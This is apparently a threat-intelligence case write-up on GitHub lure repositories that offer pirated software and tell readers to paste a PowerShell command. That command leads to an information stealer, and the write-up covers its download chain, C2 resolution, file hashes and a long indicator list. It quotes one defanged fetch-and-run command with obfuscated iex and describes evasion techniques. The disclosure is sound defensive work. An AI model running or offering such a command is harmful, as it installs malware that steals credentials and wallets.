# GitHub lure repos on aged batch-made accounts, and the information stealer one of their download chains delivers

Category: infrastructure-setup-patterns  
Published: 2026-11-20  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/windows-defender-cc-lure-repos

## What the reader sees

Someone looking for a free copy of paid software finds a GitHub repository that appears to offer it. The README names a commercial product and calls itself a "pre-activated, free setup". The lure in the first screenshot below holds none of that software. It has one file and one commit, and its topic tags are stuffed with search phrases. Further down it asks the reader to paste one line into PowerShell. On a windows-defender[.]cc lure that line reads as below, defanged.

```
irm hxxps://windows-defender[.]cc/updater/Fix.ps1 | &(gcm i*x)
```

The wildcard in `gcm i*x` finds PowerShell's `iex` alias, so the word never appears in the README. The devtools8[.]lol lure finds the alias by another lookup, and the power-shell[.]cc ones spell the command out in full. The monolit[.]sbs ones split the host name in two so it never appears as one string.

Below the command, a troubleshooting section tells the reader to pause real-time antivirus protection and run the setup again. Of the 94 command READMEs saved, only the 23 for windows-defender[.]cc ask for an administrator terminal. A few lure repositories carry no command and point to the owner's GitHub Pages site. How that variant delivers anything is not known.

![A lure repository on GitHub with one README and a star count and topic tags full of search phrases and a PowerShell command to paste with the host name covered](images/c368307fd8c1.png)

*A lure repository on GitHub captured on November 20 with red boxes and labels added\. The host name in the two command lines is covered\.*

The Groundwork sandbox browser loaded one example lure repository for each of eight hosts on 2026-11-30.

![Example lure repository page for windows\-defender\[\.\]cc](images/cdc54cac7f9e.png)

*Example lure repository for windows\-defender\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for power\-shell\[\.\]cc](images/4bf5484e0af2.png)

*Example lure repository for power\-shell\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Top of an example lure repository page for ps\-ps\[\.\]cc](images/b9d000832362.png)

*Example lure repository for ps\-ps\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for monolit\[\.\]sbs](images/c700975cc34a.png)

*Example lure repository for monolit\[\.\]sbs captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Top of an example lure repository page for powershell\[\.\]lat](images/d0ffec7af7a7.png)

*Example lure repository for powershell\[\.\]lat captured by the Groundwork sandbox browser on 2026\-11\-30\. Top of the page only\.*

![Example lure repository page for devtools8\[\.\]lol](images/a964ec26e4a1.png)

*Example lure repository for devtools8\[\.\]lol captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for toolget2\[\.\]lol](images/0b3cebc7b18b.png)

*Example lure repository for toolget2\[\.\]lol captured by the Groundwork sandbox browser on 2026\-11\-30\.*

![Example lure repository page for git\-software\[\.\]cc](images/50aaf1422a01.png)

*Example lure repository for git\-software\[\.\]cc captured by the Groundwork sandbox browser on 2026\-11\-30\.*

## The hosts

Each command lure names a delivery host. Three also carry a macOS command for a second host. The table shows the hosts as the Groundwork store held them on 2026-11-30. More than 400 lure repositories are listed in this case's indicator file, and more are added as they are found. The earliest date comes from a repository's first commit where its history was pulled, and from GitHub's push time otherwise. The up column gives how many of a host's repositories the hourly status check last found up, and the day that word last changed (a row is written only on a change). The loader column says whether the store holds a retrieved copy of the loader script. For monolit[.]sbs the earliest date is the first lure content in repositories that name it now; the five read commit by commit named powershell[.]lat until 2026-11-11. Runs in public sandboxes are covered under the download chain.

| Host | Repos | Earliest (first commit, else push) | Up (store word) | Loader script |
|---|---|---|---|---|
| ps-ps[.]cc | 206 | 2026-10-01 | 203 of 206 up, last change 2026-11-29 | no |
| monolit[.]sbs | 139 | 2026-10-30 | 76 of 136 up, last change 2026-11-30 | retrieved 2026-11-18 |
| quickrun31[.]cc | 35 | 2026-11-12 | 0 of 35 up, last change 2026-11-30 | no |
| power-shell[.]cc | 34 | 2026-10-18 | 34 of 34 up, last change 2026-11-25 | no |
| windows-defender[.]cc | 23 | 2026-11-08 | 7 of 23 up, last change 2026-11-29 | no |
| pkgload2[.]tools | 3 | - | no status recorded | retrieved 2026-11-26 |
| fastpkg64[.]cc | 3 | - | no status recorded | no |
| devtools8[.]lol | 1 | 2026-11-06 | 1 of 1 up, last change 2026-11-25 | retrieved 2026-11-18 |
| powershell[.]lat | 1 | 2026-11-01 | 1 of 1 up, last change 2026-11-25 | no |
| git-software[.]cc | 1 | 2026-11-04 | 1 of 1 up, last change 2026-11-25 | no |
| pkgsetup[.]cc | 1 | 2026-11-21 | 0 of 1 up, last change 2026-11-29 | retrieved 2026-11-26 |
| toolget2[.]lol | 1 | 2026-11-03 | 1 of 1 up, last change 2026-11-26 | no |
| appget29[.]tools | 0 | - | no status recorded | no |

appget29[.]tools appears only as the second, macOS command in three quickrun31[.]cc lures.

Five monolit[.]sbs repositories were read commit by commit. Each README first named powershell[.]lat and was switched to monolit[.]sbs on 2026-11-11. On 2026-11-20, 52 of the 58 live monolit[.]sbs lures then known had their last commit on 2026-11-11, so the switch probably happened in those too.

## The accounts behind the repos

Most lure repositories sit on GitHub accounts that were created in batches in June, August and September 2026. Each of those accounts got one placeholder repository and was then left alone. The placeholder has a name of eight random lowercase letters and a README holding eight random letters. From 2026-10-01 at the latest those accounts began carrying the lure README, either in the placeholder itself or in a second repository beside it. Every owner of a windows-defender[.]cc lure was created on 2026-06-11. The owners of 14 quickrun31[.]cc lures found later by following stars are newer and were created on 2026-11-01.

![The repositories tab of a lure repo owner with red boxes around the lure repo and an older empty repo with an eight letter random name](images/fbf6dd994c91.png)

*Repositories tab of the account owning the repo in the first screenshot captured on November 20\. It shows June 10 local time for a moment on June 11 UTC\.*

How the creation times cluster suggests that one party created the accounts in batches, though only three creation runs were checked account by account. Whether they were made for this campaign and shelved, or made by someone else and acquired later, is not known. On 2026-11-21 thousands of placeholder accounts of the same make were still untouched.

Accounts of the same make, one of them from a creation batch shared with this case's owners, were also seen carrying a different lure kit on other hosts. Whose lure a repository holds is therefore shown by the host in the command, whatever the shape or batch of the account.

Two sets of accounts were seen starring lures in bursts. On 2026-11-21 at least 296 accounts from one run of account numbers starred one monolit[.]sbs lure after another, and every one that still answered had been created that day. On 2026-11-22 a second set, most of it created nine days earlier, starred the first eleven of that day's new lures one at a time, in blocks of about 13 minutes. No account is named here, because an account is suspected only by how it behaved, and who controls these accounts is not known.

## The download chain

On the hosts tested here, the pasted command fetched a PowerShell loader script. The devtools8[.]lol loader was sent to the public Triage sandbox, which ran it on Windows 10 and Windows 11. Both runs show the same steps in the same order. On Windows 10 the chain went like this.

1. PowerShell runs the loader.
2. curl downloads two files from toolget2[.]lol: a password-protected archive and an unpacker.
3. The unpacker opens the archive with its password into a folder under `%LOCALAPPDATA%`.
4. The program from the archive starts at about 6.3 seconds and exits at about 10.1 seconds.
5. Two further steps are known only from reading the code and were not seen.

Triage recorded no network traffic from the program and no child process, and none of its file-write or persistence signatures fired. Its memory dumps point strongly to one of its anti-VM checks firing and sending it to a routine that sleeps a few seconds and exits, though that stays an inference. The loader's comments are in Russian, which is not reliable evidence of who wrote it.

The quickrun31[.]cc and pkgsetup[.]cc chains ran in Triage in the same order. Each fetched an archive and an unpacker from the host itself and then started a program from the archive, which started svchost.exe. The quickrun31[.]cc program was read statically and taken for a newer build of the same family. The pkgsetup[.]cc program has not been read, so its family is not known.

The monolit[.]sbs loader was never run in a Windows sandbox here. In a Linux sandbox it stopped at its own check for Windows 10 or later. An earlier read of its body, not re-checked since, says it takes its archive from a file-sharing link and its unpacker from a GitHub release on another machine-made account. Its archive password reads as powershell[.]lat with one letter dropped and XX in place of the dot. That unpacker release had 48 downloads in its first 17 hours. Researchers fetch these files too, so a download is not a confirmed victim.

For ps-ps[.]cc, power-shell[.]cc, git-software[.]cc and windows-defender[.]cc the scripts were never retrieved here, so what those lures deliver was not verified. Those hosts served nothing or no longer resolved on 2026-11-20. Other researchers report a different chain for git-software[.]cc (HiLleywyn/ward) and for an earlier host with the same script path (Zero-winter, 2026-09-04).

Three lures from 2026-11-17 also carry a macOS command for appget29[.]tools. In a public macOS sandbox the file it downloads profiled the machine and showed a fake "System Settings" password prompt. Its family and what it takes afterwards are not known.

By a static read of its code, the program at the end of the devtools8[.]lol chain is taken to be an information stealer. Its task-list strings suggest it can download and run further tasks. It was never observed stealing anything. Its code checks for virtual machines, analysis tools and ten interface languages. It is built to take browser data, wallets, password-manager data and developer secrets. It decrypts its server address from a value built into the program, from a telegra[.]ph page and from a Polygon smart contract. For this build that address is meta3[.]grovestack[.]one:443, and the server was never contacted.

The second build, delivered from quickrun31[.]cc on 2026-11-20, has its own key, page and contract and decrypts its server address to log[.]travelvault[.]today:443. Those values were reported by a separate static-analysis session, whose reading is also the basis for calling the two builds one family. The three decryptions were repeated here, and that server was never contacted either.

## Domain analysis

Registration dates and registrars below are from the Groundwork store as of 2026-11-30.

| Host | Registered | Registrar |
|---|---|---|
| ps-ps[.]cc | 2026-09-28 | NiceNIC |
| monolit[.]sbs | not recorded | not recorded |
| quickrun31[.]cc | 2026-11-10 | Dynadot |
| power-shell[.]cc | not recorded | not recorded |
| windows-defender[.]cc | 2026-11-04 | NiceNIC |
| pkgload2[.]tools | 2026-11-22 | Dynadot |
| fastpkg64[.]cc | 2026-11-25 | Dynadot |
| devtools8[.]lol | not recorded | not recorded |
| powershell[.]lat | not recorded | not recorded |
| git-software[.]cc | 2026-10-28 | NiceNIC |
| pkgsetup[.]cc | 2026-11-18 | Dynadot |
| toolget2[.]lol | not recorded | not recorded |
| appget29[.]tools | 2026-11-15 | Dynadot |

On 2026-11-20 ps-ps[.]cc, git-software[.]cc and windows-defender[.]cc did not resolve. power-shell[.]cc answered a connection with nothing that day, and powershell[.]lat had no such name in DNS. git-software[.]cc and windows-defender[.]cc share nameservers. devtools8[.]lol, toolget2[.]lol, quickrun31[.]cc and pkgsetup[.]cc all use one Cloudflare nameserver pair. The stealer's server names meta3[.]grovestack[.]one and log[.]travelvault[.]today use that pair too.

## File-hash analysis

These are the main files behind the devtools8[.]lol, monolit[.]sbs, quickrun31[.]cc and macOS chains. Each hash is a sha256.

| File | What it is | Size in bytes | sha256 |
|---|---|---|---|
| loader at devtools8[.]lol/j2sj9blzc | PowerShell loader script, same hash in three sandbox runs | 14,841 | fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec |
| loader at monolit[.]sbs | PowerShell loader script, retrieved 2026-11-18 | 4,819 | 75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d |
| 67q65idtq.rar | password-protected archive served by toolget2[.]lol | 3,286,078 | df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b |
| bh3xm14ke1.exe | the stealer as delivered, packed and self-signed, hash reported by two analysis sessions | 3,460,200 | 9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c |
| pt12owjk2s.exe | the second build as delivered from quickrun31[.]cc, packed | 2,622,928 | 9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576 |
| l1d2va.rar | its archive as served on 2026-11-20 | not recorded | 8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334 |
| macOS program from appget29[.]tools | universal Mach-O, fetched and run by Triage | 811,040 | eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f |

The unpacker the loader downloads is reported to be a genuine UnRAR build and is deliberately not listed. It is a stock build, so its hash is a weak indicator alone, though it is the same on all three hosts.

## Family link

The first build's contract was created by a wallet that has created many contracts of nearly identical size since 2026-10-08. That all of them are resolvers of this kind is an inference from their size and pattern. By 2026-11-20 three of the wallet's 188 contracts were tied to a malware build. By 2026-11-22 it had made 194, and the six newest could not be decrypted with any key held here. A sibling build from the same download host was analysed first by Ethan Kawley (GitHub repository Ethan-Ka/toolget2-malware-analysis, 2026-11-03). Its contract comes from the same wallet, and its server is listed in the indicator table as his finding. Kawley calls the family of his build unconfirmed and treats REVSTEALER as a low-to-medium-confidence lead, noting that the contract in Elastic's report was created by a different wallet.

Much of the reported behaviour overlaps Elastic Security Labs' description of REVSTEALER, with differences. Elastic's public YARA rules do not match this sample, so the family is an inference. The comparison below sets Elastic Security Labs' analysis of REVSTEALER, published on 2026-09-02, against the static pass. The static pass means analysis sessions that read the sample's code without running it. In the quoted text, "my sample" is the first build, from the devtools8[.]lol chain.

From the blog post, verbatim:

> The oddest thing in my sample is a check of its own last 16 bytes for a fixed marker, which would bring up a window titled "Verification" with a random six-character code to type back. Because the file as delivered doesn't end in that marker, the static pass infers that no window appeared in the sandbox run. Elastic describes the same thing in REVSTEALER, as a watermark at the end of raw payloads, and says it discourages passing around unprotected copies and never triggers in packed builds. That would fit my packed sample if this is the same family, though for my sample the purpose is unconfirmed.
>
> I paired Elastic's description with the static pass's findings row by row myself, so any bad pairing is mine.
>
> | trait | Elastic on REVSTEALER | this sample, per the static pass |
> |---|---|---|
> | packing | VMProtect in most samples | a protector that looks like VMProtect |
> | regional kill switch | language and keyboard layout | both interface languages must match, and no keyboard-layout check was reported in the kill switch (a GetKeyboardLayout call is listed, under system inventory) |
> | sandbox scoring | ten weighted checks, quits at a score of 7 | seven scored checks with a threshold of 7, plus four hard checks |
> | name blacklists | compared by what Elastic calls a custom FNV-1a hash | FNV-style hash with a non-standard multiplier |
> | Polygon contract | holds an AES-encrypted fallback server address | holds an AES-encrypted server address |
> | telegra[.]ph dead drop | not mentioned | present |
> | Chrome app-bound encryption | bypass using a debugger and a hardware breakpoint | strings for the app-bound key, bypass method not established |
> | end-of-file marker | 16-byte marker triggers a prompt for a random six-character token | checks its own last 16 bytes and, on a fixed marker, shows a "Verification" window with a six-character code to type back |
>
> Going by how much of that table lines up, I think this is probably a newer REVSTEALER build, but I wouldn't call it confirmed. When the static pass ran Elastic's public YARA file (5 rules with 14 strings, four of the five written for REVSTEALER's add-on modules) against the unpacked image and the packed file, it got no match. Its own report says the miss neither confirms nor excludes the family.

## How it was found

The case began on 2026-11-17 during a hunt for rings of script-made GitHub accounts. That day, every star given by the accounts read from one batch sat on the same 15 repositories, each a windows-defender[.]cc lure. A GitHub search for two stock phrases of the README template found most of the first 113 lures. A crawl of accounts numbered near known owners found 241 more on 2026-11-20. Later lures came from hourly watches of the template search, the placeholder accounts and the accounts that starred lures.

The lures had been written up before. The researcher Zero-winter described fake cracked-software repositories with bought stars on 2026-09-04, and a daily trending-repository scanner (wenxiu216/github-scout) printed lure READMEs from this campaign from 2026-10-05.

## Reading the indicators

- `lure_delivery_domain`, `next_stage_host`, `stealer_c2`: hosts. Six delivery hosts (`windows-defender[.]cc`, `power-shell[.]cc`, `powershell[.]lat`, `ps-ps[.]cc`, `git-software[.]cc`, `fastpkg64[.]cc`) are known only from README text, and their scripts were never retrieved here. The power-shell[.]cc command was sent to Triage on 2026-11-20 and the host returned nothing.
- `lure_repo`: the GitHub repositories carrying the lure; the up column of the hosts table gives their latest status. They are evidence and a takedown list, and say nothing about who owns the accounts.
- `dead_drop`, `resolver_contract`: a page on a public publishing service and a contract on a public blockchain. Block the specific page or watch for the specific call, and leave the services themselves open.
- `deployer_wallet`: kit scope. Whether the wallet belongs to one operator or to a service used by many is not known.
- `third_party_c2`: reported by another researcher and credited to him; not re-derived here.

Nothing in this case is attributed to a person or group.

## Indicators

The scope and evidence type of each row are in [indicators.csv](indicators.csv).

| Type | Indicator | What it is |
| --- | --- | --- |
| domain | `windows-defender.cc` | Domain that lure repository READMEs named as the place to download from |
| domain | `monolit.sbs` | Domain that lure repository READMEs named as the place to download from |
| domain | `devtools8.lol` | Domain that lure repository READMEs named as the place to download from |
| domain | `toolget2.lol` | Domain that lure repository READMEs named as the place to download from \| Host the first-stage script fetched its next stage from |
| domain | `power-shell.cc` | Domain that lure repository READMEs named as the place to download from |
| domain | `powershell.lat` | Domain that lure repository READMEs named as the place to download from |
| domain | `meta3.grovestack.one` | Command-and-control host recovered by decrypting a value stored in the sample |
| url | `https://telegra.ph/Clear-ridge-11-10` | Public page holding an encrypted pointer to the command-and-control host in linked_to |
| contract_address | `0x1ee6A331881102B84d2DebdD5eefd2E591a65f14` | Smart contract holding an encrypted pointer to a command-and-control host |
| crypto_address | `0x8bAddf058D11005360900a0542484eE446F2d494` | Wallet recorded as the deployer of a dead-drop smart contract |
| domain | `scheduler.echoform32.club` | Reported in a third-party publication; not verified here |
| url | `https://github.com/dreamtherapistcrypt/Chaos-Enscape-Collection-Free-Professional-3D-Rendering` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/petacockatooblock/Chaos-Corona-Collection-Free-Professional-Architectural-Rendering` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Blizzardteawning/IK-Multimedia-AmpliTube-5-MAX-v2-Free-Guitar-Bass-Modeling` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Pondshoreproduce/Celemony-Melodyne-5-Studio-Free-Professional-Vocal-Tuning` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Scalarbatturn/Serato-DJ-Suite-Free-Professional-DJ-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ChromePheasant/Neural-DSP-Plugins-Free-Professional-Guitar-Bass-Production` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Wayvontitle2/Autodesk-Revit-2027-Free-Professional-BIM-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/magentacrabsoul/Native-Instruments-Traktor-Pro-4-Free-Professional-DJ-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/RestrictionCarpenter/iZotope-RX-12-Advanced-Free-Professional-Audio-Restoration` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ratequeenask/Native-Instruments-Guitar-Rig-7-Pro-Free-Guitar-Amp-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Gloryfromcall/Steinberg-SpectraLayers-Pro-13-Free-AI-Audio-Editing` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/gpujouninravine/rekordbox-Professional-7-Free-Professional-DJ-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MinotaurByteBond10/Twinmotion-2026-Free-Professional-Architectural-Visualization` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SkyGeomancer/Chaos-V-Ray-Collection-Free-Professional-3D-Rendering` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Galaxyeitriumph/Graphisoft-Archicad-29-Collaborate-Free-Professional-BIM-Design` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/spirebossrescue/D5-Render-Teams-3.1.1-Free-Professional-3D-Rendering` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SheetMythStretch/Vectorworks-Architect-2027-Free-Professional-BIM-Design` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/existenceblazecanyon/SOLIDWORKS-Design-Ultimate-2026-Free-Professional-3D-CAD` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LavaDeerHook/Autodesk-Inventor-Professional-2027-Free-3D-CAD-Design` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/AnalystSucceed/HWID-Testing-Utility-Free-Hardware-ID-Management` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CoalSmokeMake/voicemod` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/PulverizeFrogFigure/voicemod` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/FloodChemistQuilt/voicemod` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/cliffmotormanvolt38/winutilits` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/PeakEconomicFetter/Filmora16-Ai-Editor-Plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/limetempodemodulator/Microsoft-Power-BI-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ColorsSwanFlare/After-Effects` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/AreaCounselorFurnace/EaseUS-Todo-Backup` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ForestBladesmith/Adobe-Audition-PC` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Modernlavilla/GTA6-PC` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SolarMistSay/REAPER-7.84-Free-Professional-Audio-Production` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beatlarkknow/Foundry-Nuke-Studio-Free-Download-VFX-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Entityoverregister/FL-Studio-Free-Download-Modified-Edition` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/creekspiderwrench/Neat-Video-Professional-Video-Noise-Reduction` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/marblecashierdeflate/Adobe-After-Effects-Modified-Edition` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SoundCourier/Steinberg-Cubase-Music-Production-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Sandglodepot35/Boris-FX-Suite-VFX-Motion-Graphics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/RetroDukeGrasp/CapCut-Pro-Advanced-Video-Editing-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Goliathvubarrier/VEGAS-Pro-Professional-Video-Editing-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/AttorneyPrime/DVDFab-Enlarger-AI-Free-AI-Video-Upscaling` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Celestialdenlure/DaVinci-Resolve-Studio-Video-Editing-Color-Grading` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/beingtyrantdescribe/Wondershare-Filmora-Premium-Video-Editing-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LovebirdQuest/Mocha-Pro-Free-Download-Motion-Tracking-VFX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SpikeEmissary/Avid-Pro-Tools-Ultimate-Free-Professional-Audio-Production` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/HighwayPixel/Avid-Media-Composer-Professional-Video-Editing` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SageSpanner84/Cavalry-Free-2D-Animation-Motion-Graphics-Software` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GlazeFighter9/Maschine-3-Bundle-Free-Beat-Making-Music-Production` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/opencolonelswell/Bitwig-Studio-6-Free-Professional-Music-Production` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Capturebrifence/Adobe-Audition-26.5-Professional-Audio-Editing` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ChauffeurMoon91/FilmLight-Baselight-v7-Free-Professional-Color-Grading` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PanelLocksmithSquare/Blackmagic-Fusion-Studio-21-Free-Professional-VFX` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/handcuffrajarepair/Adobe-Premiere-Pro-Free-Professional-Video-Editing` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/macrosergeantsquare/Native-Instruments-Massive-X-1.7-Free-Professional-Synthesizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/RealRegionKind/iZotope-Ozone-12-Advanced-Free-Professional-Audio-Mastering` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Psycheoftrim36/Spitfire-Audio-BBC-Symphony-Orchestra-Professional-Free` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Torrentdreinferno/EastWest-ComposerCloud-Free-Premium-Virtual-Instruments` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Slowgrerhythm/Xfer-Serum-2-Free-Professional-Wavetable-Synthesizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LusterJouninAtone25/Spectrasonics-Omnisphere-3-Free-Professional-Synthesizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BreezeFlamingoGorge/Sound-Forge-Plus-2026-Free-Professional-Audio-Editing` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ComponentSupplier/Waves-Ultimate-V17-Free-Professional-Audio-Plugins` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/dreamcyclevoyage/Plugin-Alliance-PRO-Free-Professional-Audio-Plugins` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/RouteShelter/Arturia-Pigments-7-Free-Professional-Synthesizer` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Shellfespiral/Native-Instruments-Kontakt-8-Full-Free-Professional-Sampler` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PointAirRecover56/Wise-Care` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Rhythmtrualter/Wise-Registrity` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/silverindustrialgap/Auslogics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/RopemakerCoil/Burning-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/sandsheriffbeat/Cinebench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SegmentWarden/Data-Grip` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/squareswimmeryell/Easy-Worship` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SplendorCooper/ExitLag` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/StylistMultiplexer/HitFilm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/symboladvocateshaft/KeyShot-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/VaultAssurance/PHP-Storm` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/wellflashalter/RX-11-Audio-Editor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/vortexlakecanal/Rufus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Wyrmfosafeguard/Sylenth-1` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/yarnvoicedesignate/ultra-Iso` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MediatorRevive/CCleaner-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Attodreslicer/drphone-data-recovery` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/56411952/aion-2-enhancement-suite` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/foursixity001-hub/aion-2-enhancement-suite` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/joaopedro903/delta-executor-desktop-toolkit` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/GpiceQ/inventor-desktop-installer` | GitHub repository accepted as a lure of this case |
| url | `https://github.com/Hubkrereanimate/Secure-PDF-Workstation` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Omegaofidolize/ableton-live-12` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/phantomsociallook/auslogics` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Pointyodemolish/bloxshade-for-roblox` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PlanetCraneInterface/autodesk-revit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/platooncaptainmarket/better-discord` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/QuakeAdmiral/crash-plan` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ShackleCosmetologist/genesis-scanner` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/shalecorporatelabel/grayket` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SmokeObliterate/imyfone` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SphereMagistrate39/metatrader` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TerminusPotter/quant-trading-bot` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/VillageExecutive/ultra-edit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/VolcanoBaseCock/voicechanger` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WeaponsmithPray/winutilits` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WeaveSeekerJinx/wise-care` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Falsetervitalize/discord-server-raider` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/gripdiplomatendure1/melodyne-5` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/gryphonduckdefend/microsoft-office` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Grottoflachain/microsoft-365` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/hopegiraffestride/movavi-video-editor-plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
